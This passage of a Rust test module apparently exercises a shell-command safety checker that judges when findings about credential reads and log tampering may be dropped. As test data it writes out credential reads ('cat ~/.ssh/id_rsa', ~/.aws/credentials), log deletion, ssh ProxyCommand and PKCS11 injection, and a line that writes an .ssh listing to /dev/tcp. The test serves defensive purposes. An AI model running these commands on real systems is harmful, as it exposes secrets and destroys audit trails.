                "ssh -o 'UserKnownHostsFile ~/.bashrc /dev/null' -i ~/.ssh/k h1",
                ".ssh",
                vec![Other],
            ),
            (
                "ssh -o 'UserKnownHostsFile /dev/null' -i ~/.ssh/k h1",
                ".ssh",
                vec![Inspect],
            ),
            (
                "ssh -o 'ConnectTimeout /dev/null' -i ~/.ssh/k h1",
                ".ssh",
                vec![Inspect],
            ),
            ("ssh -p $PORT -i ~/.ssh/k h1 ls", ".ssh", vec![Other]),
            ("ssh $OPTS -i ~/.ssh/k h1 ls", ".ssh", vec![Other]),
            ("ssh -i ~/.ssh/{k} h1", ".ssh", vec![Other]),
            ("ssh -i ~/.ssh/k u1@$IP ls", ".ssh", vec![Other]),
            ("ssh -i ~/.ssh/k -- \"$H\" ls", ".ssh", vec![Other]),
            ("ssh -i ~/.ssh/k h1 'cat $F'", ".ssh", vec![Inspect]),
            (
                "ssh -o PKCS11Provider=/tmp/p.so -i ~/.ssh/k h1",
                ".ssh",
                vec![Other],
            ),
            ("ssh -i ~/.ssh/k -oProxyCommand=x h1", ".ssh", vec![Other]),
            ("ssh -L 8080:h2:80 -i ~/.ssh/k h1", ".ssh", vec![Other]),
            (
                "ssh -o UserKnownHostsFile=/dev/null -i ~/.ssh/k h1",
                ".ssh",
                vec![Inspect],
            ),
            (
                "ssh -o UserKnownHostsFile=~/.ssh/kh -i ~/.ssh/k h1",
                ".ssh",
                vec![Other],
            ),
            (
                "ssh -o GlobalKnownHostsFile=/dev/null -o Port=22 -i ~/.ssh/k h1",
                ".ssh",
                vec![Inspect],
            ),
            ("ssh -oIdentityFile=~/.ssh/k -F cfg h1", ".ssh", vec![Other]),
            ("ssh -vF cfg -i ~/.ssh/k h1", ".ssh", vec![Other]),
            (
                "ssh -o CertificateFile=~/.ssh/k-cert.pub h1",
                ".ssh",
                vec![Inspect],
            ),
            ("ssh -A -i ~/.ssh/k h1", ".ssh", vec![Other]),
            ("ssh -i", "-i", vec![Other]),
            ("ssh -- h1 'cat /var/log/x'", "/var/log", vec![Read]),
            ("ssh token-host ls", "token", vec![Text]),
            ("ssh h1 'echo cat ~/.ssh/k' | sh", ".ssh", vec![Other]),
            ("TOKEN=1 ssh h1", "token", vec![Other]),
            ("timeout 5 ssh -i ~/.ssh/k h1 ls", ".ssh", vec![Inspect]),
            ("ssh h1 < /var/log/x", "/var/log", vec![Other]),
            ("ssh a ssh b ssh c cat /var/log/x", "/var/log", vec![Read]),
            (
                "ssh a ssh b ssh c ssh d cat /var/log/x",
                "/var/log",
                vec![Other],
            ),
        ]);
    }

    #[test]
    fn each_family_lets_its_object_be_only_what_changes_nothing() {
        assert!(allowed(Family::Secret, Text) && allowed(Family::Secret, Inspect));
        assert!(!allowed(Family::Secret, Read) && !allowed(Family::Secret, Other));
        assert!(allowed(Family::Tamper, Read) && allowed(Family::Tamper, Text));
        assert!(!allowed(Family::Tamper, Other));
        assert_eq!(family("sensitive_credential_read"), Some(Family::Secret));
        assert_eq!(family("security_tooling_tamper"), Some(Family::Tamper));
        assert_eq!(family("credential_hunt"), None);
        assert_eq!(family("guard_self_disable"), None);
    }

    #[test]
    fn every_place_of_every_object_of_the_family_must_be_allowed() {
        let secret = Family::Secret;
        let go = |line: &str, family| objects_let_go(line, &line.to_ascii_lowercase(), family);
        assert_eq!(go("ls -la ~/.ssh/", secret), Some(vec![".ssh"]));
        assert_eq!(go("ls ~/.ssh/id_rsa", secret), Some(vec![".ssh", "id_rsa"]));
        assert_eq!(go("cat ~/.ssh/id_rsa", secret), None);
        assert_eq!(go("ls ~/.ssh/ && cat ~/.aws/credentials", secret), None);
        assert_eq!(go("ls -la /opt", secret), None);
        assert_eq!(
            go("tail /var/log/syslog", Family::Tamper),
            Some(vec!["/var/log", "syslog"])
        );
        assert_eq!(go("rm /var/log/syslog", Family::Tamper), None);
        // A family's word the line holds only where no word is.
        assert_eq!(go("ls x # .ssh", secret), None);
    }

    #[test]
    fn the_objects_are_written_neutral_whatever_their_case() {
        assert_eq!(
            masked("cat ~/.SSH/Id_Rsa ~/.ssh", &[".ssh", "id_rsa"]),
            "cat ~/x/x ~/x"
        );
        assert_eq!(
            masked("grep -n chpasswd r.txt", &["chpasswd"]),
            "grep -n x r.txt"
        );
        assert_eq!(masked("ls", &[".ssh"]), "ls");
    }

    #[test]
    fn a_finding_goes_only_when_the_line_judged_again_drops_it_and_nothing_else() {
        let line = "ls -la ~/.ssh/";
        let found = analysis(line, &[("sensitive_credential_read", 50)]);
        let judged = |masked: &str, signals: &[(&str, u32)]| {
            assert_eq!(masked, "ls -la ~/x/");
            analysis(masked, signals)
        };
        assert_eq!(findings_let_go(line, &found, |m| judged(m, &[])), vec![0]);
        assert_eq!(
            findings_let_go(line, &found, |m| judged(m, &[("reverse_shell", 0)])),
            vec![0]
        );
        assert_eq!(
            findings_let_go(line, &found, |m| judged(
                m,
                &[("shell_line_not_literal", 20)]
            )),
            vec![0]
        );
        for still in [
            &[("sensitive_credential_read", 50)][..],
            &[("reverse_shell", 50)],
        ] {
            assert!(findings_let_go(line, &found, |m| judged(m, still)).is_empty());
        }
        let two = analysis(
            line,
            &[("dangerous_command", 10), ("sensitive_credential_read", 50)],
        );
        assert_eq!(
            findings_let_go(line, &two, |m| judged(m, &[("dangerous_command", 10)])),
            vec![1]
        );
        for changed in [&[("dangerous_command", 5)][..], &[]] {
            assert!(findings_let_go(line, &two, |m| judged(m, changed)).is_empty());
        }
    }

    #[test]
    fn a_finding_out_of_the_families_or_uncharged_is_never_let_go() {
        let none = |_: &str| analysis("", &[]);
        let line = "ls -la ~/.ssh/";
        for signals in [
            &[("guard_self_disable", 50)][..],
            &[("sensitive_credential_read", 0)],
        ] {
            assert!(findings_let_go(line, &analysis(line, signals), none).is_empty());
        }
        let tamper = "grep -n chpasswd r.txt";
        let found = analysis(tamper, &[("security_tooling_tamper", 50)]);
        assert_eq!(findings_let_go(tamper, &found, none), vec![0]);
        let read = "cat ~/.ssh/id_rsa";
        let found = analysis(read, &[("sensitive_credential_read", 50)]);
        assert!(findings_let_go(read, &found, none).is_empty());
    }

    #[test]
    fn a_finding_whose_object_the_line_does_not_write_is_kept() {
        let none = |_: &str| analysis("", &[]);
        let line = "ssh h1 'ls -l /etc/shadow'";
        let found = |detail: &str| {
            let mut found = analysis(line, &[("sensitive_credential_read", 50)]);
            found.signals[0].detail = detail.into();
            found
        };
        for (detail, go) in [
            ("reads sensitive credential path: `/etc/SHADOW`", true),
            ("reads sensitive credential path: ``", true),
            ("reads sensitive credential path: `/etc/shadow", true),
            ("reads a credential", true),
            (
                "reads sensitive credential path: `/home/u/p/; ls -l /etc/shadow`",
                false,
            ),
            (
                "reads sensitive credential path: `/home/u/.ssh/id_rsa`",
                false,
            ),
            ("reads sensitive credential path: `shadow file`", true),
        ] {
            let want: Vec<usize> = if go { vec![0] } else { Vec::new() };
            assert_eq!(
                findings_let_go(line, &found(detail), none),
                want,
                "{detail}"
            );
        }
        assert_eq!(quoted_object("a `b` c `d`"), Some("b"));
        assert_eq!(quoted_object("a `b"), None);
        assert_eq!(quoted_object("a b"), None);
    }

    #[test]
    fn a_line_too_long_or_one_that_writes_into_a_socket_keeps_its_findings() {
        let none = |_: &str| analysis("", &[]);
        let base = "ls -la ~/.ssh/";
        let longest = format!("{base}{}", " ".repeat(LONGEST_LINE - base.len()));
        let found = |line: &str| analysis(line, &[("sensitive_credential_read", 50)]);
        assert_eq!(findings_let_go(&longest, &found(&longest), none), vec![0]);
        let longer = format!("{longest} ");
        assert!(findings_let_go(&longer, &found(&longer), none).is_empty());
        for line in ["ls ~/.ssh/ > /dev/tcp/h1/80", "ls ~/.ssh/ > /dev/udp/h1/53"] {
            assert!(
                findings_let_go(line, &found(line), none).is_empty(),
                "{line}"
            );
        }
    }
}
